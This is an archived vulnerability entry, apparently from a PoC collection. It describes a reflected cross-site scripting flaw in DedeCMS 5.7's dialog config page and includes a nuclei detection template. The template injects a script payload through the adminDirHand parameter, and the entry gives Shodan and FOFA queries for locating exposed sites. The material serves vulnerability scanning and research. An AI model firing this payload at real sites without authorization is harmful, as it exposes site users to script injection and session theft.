---
title: 'dedecms-config-xss: DedeCMS 5.7 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: dedecms
product: DedeCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-config-xss.yaml
biupoc_url: https://poc.biu.life/ti/sdENKZVVPiqpIgFtUlIb9zJolDW8xRZFtRCGp1d3Y72L4V2TlwnR_yG7kSBEWP_LgH4bbJhcI42yF28aXe_ccbKXqUHwgGj4Gixc-eA
references:
- https://nvd.nist.gov/vuln/detail/CVE-2024-46372
- https://github.com/advisories/ghsa-8xm6-xvjm-2cj7
- https://www.cnblogs.com/security4399/p/3493234.html
- https://nvd.nist.gov/vuln/detail/CVE-2024-28676
- https://www.cvedetails.com/cve/CVE-2023-31757/
- https://github.com/gaorenyusi/gaorenyusi/blob/main/CVE-2024-46372.md
- https://vuldb.com/submit/452969
- https://nvd.nist.gov/vuln/detail/CVE-2024-29660
- https://github.com/ky-j/dedecms/issues/9
- https://blog.csdn.net/weixin_45996361/article/details/125882580
---

# dedecms-config-xss: DedeCMS 5.7 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sdENKZVVPiqpIgFtUlIb9zJolDW8xRZFtRCGp1d3Y72L4V2TlwnR_yG7kSBEWP_LgH4bbJhcI42yF28aXe_ccbKXqUHwgGj4Gixc-eA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DedeCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DeDeCMS 5.7 contains a cross-site scripting vulnerability in the '/include/dialog/config.php' file. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site.shodan: http.html:"DedeCms"fofa: app="DedeCMS"

## PoC

```yaml
id: dedecms-config-xss

info:
  name: DedeCMS 5.7 - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    DeDeCMS 5.7 contains a cross-site scripting vulnerability in the '/include/dialog/config.php' file. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site.
  reference:
    - https://www.zilyun.com/8665.html
    - https://www.60ru.com/161.html
    - https://www.cnblogs.com/milantgh/p/3615853.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
    cpe: cpe:2.3:a:dedecms:dedecms:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"DedeCms"
    product: dedecms
    vendor: dedecms
  tags: dedecms,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/include/dialog/config.php?adminDirHand=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "location='../../</script><script>alert(document.domain)</script>"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210084d0f4d45048894ee05dfb84e52cf3b04d5f49aff7d31c73599fd27bd324bffe0221008abd2b42a4a820721478595feb6ae2ca19fe834e12cac94407b3fee233869fe1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dedecms-config-xss-dedecms-5-7-cross-site-scripting.yaml`](../../pocs/2025/2025_dedecms-config-xss-dedecms-5-7-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-config-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-46372
- https://github.com/advisories/ghsa-8xm6-xvjm-2cj7
- https://www.cnblogs.com/security4399/p/3493234.html
- https://nvd.nist.gov/vuln/detail/CVE-2024-28676
- https://www.cvedetails.com/cve/CVE-2023-31757/
- https://github.com/gaorenyusi/gaorenyusi/blob/main/CVE-2024-46372.md
- https://vuldb.com/submit/452969
- https://nvd.nist.gov/vuln/detail/CVE-2024-29660
- https://github.com/ky-j/dedecms/issues/9
- https://blog.csdn.net/weixin_45996361/article/details/125882580
